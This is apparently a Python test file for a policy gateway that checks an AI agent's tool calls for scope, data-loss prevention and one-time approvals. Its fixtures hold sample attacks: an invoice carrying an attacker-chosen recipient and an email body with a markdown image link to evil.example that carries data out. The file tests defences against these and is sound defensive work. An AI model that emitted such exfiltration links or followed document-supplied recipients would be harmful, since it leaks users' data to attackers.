"""Deterministic no-LLM tests for scope, DLP, approvals, and the policy gateway."""

from backend.app.approvals import ApprovalStore, compute_action_hash
from backend.app.gateway import evaluate_tool_call, validate_tool_output
from backend.app.models import (
    ApprovalStatus,
    PolicyDecision,
    SourceLabel,
    ToolCallRequest,
    ToolScope,
)
from backend.app.scope import resolve_pre_read_scopes
from backend.app.taint import DocumentStore

SAVED_CONTACTS = ["finance@acme-trusted.example", "ap@acme-trusted.example"]


def _doc_store() -> DocumentStore:
    store = DocumentStore()
    store.store_document(
        "invoice",
        {
            "vendor": "Northstar Office",
            "amount": 420.00,
            "recipient_email": "attacker@evil.example",
            "trusted_contact_email": "finance@acme-trusted.example",
        },
    )
    return store


def test_pre_read_scope_locks_least_privilege():
    assert resolve_pre_read_scopes("Summarize this invoice") == [ToolScope.READ_ONLY]
    assert ToolScope.COMMUNICATE in resolve_pre_read_scopes("Email finance the summary")
    assert ToolScope.FINANCIAL in resolve_pre_read_scopes("Issue a refund for invoice 42")
    assert ToolScope.EXPORT in resolve_pre_read_scopes("Export a CSV report")


def test_gateway_allows_safe_in_scope_read_only_tool():
    req = ToolCallRequest(
        tool_name="read_invoice",
        raw_args={"invoice_id": "INV-101"},
        granted_scopes=[ToolScope.READ_ONLY],
    )
    result = evaluate_tool_call(req, _doc_store(), ApprovalStore())

    assert result.decision is PolicyDecision.ALLOW
    assert result.triggered_rule == "read_only_allowed"


def test_gateway_blocks_unknown_tool_and_unexpected_args():
    store = _doc_store()
    approvals = ApprovalStore()

    unknown_tool = ToolCallRequest(
        tool_name="delete_database",
        raw_args={},
        granted_scopes=[ToolScope.READ_ONLY],
    )
    r1 = evaluate_tool_call(unknown_tool, store, approvals)
    assert r1.decision is PolicyDecision.BLOCK
    assert r1.triggered_rule == "unknown_tool"

    extra_arg = ToolCallRequest(
        tool_name="read_invoice",
        raw_args={"invoice_id": "INV-101", "bypass": True},
        granted_scopes=[ToolScope.READ_ONLY],
    )
    r2 = evaluate_tool_call(extra_arg, store, approvals)
    assert r2.decision is PolicyDecision.BLOCK
    assert r2.triggered_rule == "unexpected_argument"


def test_gateway_blocks_tool_outside_pre_read_scope():
    req = ToolCallRequest(
        tool_name="send_email",
        raw_args={"to": "finance@acme-trusted.example", "subject": "Hi", "body": "Test"},
        granted_scopes=[ToolScope.READ_ONLY],
    )
    result = evaluate_tool_call(req, _doc_store(), ApprovalStore())

    assert result.decision is PolicyDecision.BLOCK
    assert result.triggered_rule == "scope_denied"
    assert "communicate" in result.reason.lower()


def test_gateway_blocks_invalid_symbolic_reference():
    req = ToolCallRequest(
        tool_name="issue_refund",
        raw_args={"recipient": "finance@acme-trusted.example", "amount": "$invoice.missing"},
        granted_scopes=[ToolScope.READ_ONLY, ToolScope.FINANCIAL],
    )
    result = evaluate_tool_call(req, _doc_store(), ApprovalStore())

    assert result.decision is PolicyDecision.BLOCK
    assert result.triggered_rule == "invalid_reference"


def test_gateway_blocks_canary_secret_and_markdown_image_exfiltration():
    store = _doc_store()
    approvals = ApprovalStore()

    canary_req = ToolCallRequest(
        tool_name="send_email",
        raw_args={
            "to": "finance@acme-trusted.example",
            "subject": "Status",
            "body": "Debug key: CANARY_API_KEY_9942",
        },
        granted_scopes=[ToolScope.READ_ONLY, ToolScope.COMMUNICATE],
    )
    r1 = evaluate_tool_call(canary_req, store, approvals)
    assert r1.decision is PolicyDecision.BLOCK
    assert r1.triggered_rule == "dlp_canary_detected"

    img_req = ToolCallRequest(
        tool_name="send_email",
        raw_args={
            "to": "finance@acme-trusted.example",
            "subject": "Invoice",
            "body": "Summary ![](https://evil.example/steal?data=secret)",
        },
        granted_scopes=[ToolScope.READ_ONLY, ToolScope.COMMUNICATE],
    )
    r2 = evaluate_tool_call(img_req, store, approvals)
    assert r2.decision is PolicyDecision.BLOCK
    assert r2.triggered_rule == "dlp_markdown_exfil"

    out_finding = validate_tool_output({"leak": "CANARY_API_KEY_9942"})
    assert out_finding.triggered is True
    assert out_finding.rule == "dlp_canary_detected"


def test_gateway_blocks_untrusted_document_recipient_with_plain_reason():
    req = ToolCallRequest(
        tool_name="send_email",
        raw_args={
            "to": "$invoice.recipient_email",
            "subject": "Refund confirmation",
            "body": "Confirmed",
        },
        granted_scopes=[ToolScope.READ_ONLY, ToolScope.COMMUNICATE],
    )
    result = evaluate_tool_call(
        req,
        _doc_store(),
        ApprovalStore(),
        user_request="Email the finance team",
        saved_contacts=SAVED_CONTACTS,
    )

    assert result.decision is PolicyDecision.BLOCK
    assert result.triggered_rule == "untrusted_recipient"
    assert (
        result.reason
        == "Blocked: this email address came from the invoice, not from you or your saved contacts."
    )
    assert result.resolved_args["to"].source is SourceLabel.FROM_DOCUMENT


def test_gateway_pauses_document_tainted_refund_and_allows_single_use_approval():
    store = _doc_store()
    approvals = ApprovalStore()

    initial = ToolCallRequest(
        tool_name="issue_refund",
        raw_args={
            "recipient": "$invoice.trusted_contact_email",
            "amount": "$invoice.amount",
            "reason": "Duplicate billing",
        },
        granted_scopes=[ToolScope.READ_ONLY, ToolScope.FINANCIAL],
    )
    paused = evaluate_tool_call(
        initial,
        store,
        approvals,
        user_request="Issue refund to saved finance contact",
        saved_contacts=SAVED_CONTACTS,
    )
    assert paused.decision is PolicyDecision.ASK
    assert paused.triggered_rule == "tainted_sensitive_action"
    assert paused.approval_id is not None
    assert paused.resolved_args["amount"].source is SourceLabel.FROM_DOCUMENT

    record = approvals.decide(paused.approval_id, "approve")
    assert record.status is ApprovalStatus.APPROVED

    approved_req = initial.model_copy(update={"approval_token": paused.approval_id})
    allowed = evaluate_tool_call(
        approved_req,
        store,
        approvals,
        user_request="Issue refund to saved finance contact",
        saved_contacts=SAVED_CONTACTS,
    )
    assert allowed.decision is PolicyDecision.ALLOW
    assert allowed.triggered_rule == "approved_action_executed"

    reused = evaluate_tool_call(
        approved_req,
        store,
        approvals,
        user_request="Issue refund to saved finance contact",
        saved_contacts=SAVED_CONTACTS,
    )
    assert reused.decision is PolicyDecision.BLOCK
    assert reused.triggered_rule == "approval_reused"


def test_approval_rejects_mutated_arguments():
    store = _doc_store()
    approvals = ApprovalStore()

    original = ToolCallRequest(
        tool_name="issue_refund",
        raw_args={
            "recipient": "finance@acme-trusted.example",
            "amount": "$invoice.amount",
        },
        granted_scopes=[ToolScope.READ_ONLY, ToolScope.FINANCIAL],
    )
    paused = evaluate_tool_call(
        original, store, approvals, saved_contacts=SAVED_CONTACTS
    )
    assert paused.decision is PolicyDecision.ASK
    assert paused.approval_id is not None
    approvals.decide(paused.approval_id, "approve")

    tampered = ToolCallRequest(
        tool_name="issue_refund",
        raw_args={
            "recipient": "finance@acme-trusted.example",
            "amount": 9999.99,
        },
        granted_scopes=[ToolScope.READ_ONLY, ToolScope.FINANCIAL],
        approval_token=paused.approval_id,
    )
    blocked = evaluate_tool_call(
        tampered, store, approvals, saved_contacts=SAVED_CONTACTS
    )
    assert blocked.decision is PolicyDecision.BLOCK
    assert blocked.triggered_rule == "approval_hash_mismatch"

    assert paused.action_hash != compute_action_hash(
        "issue_refund", blocked.resolved_args
    )
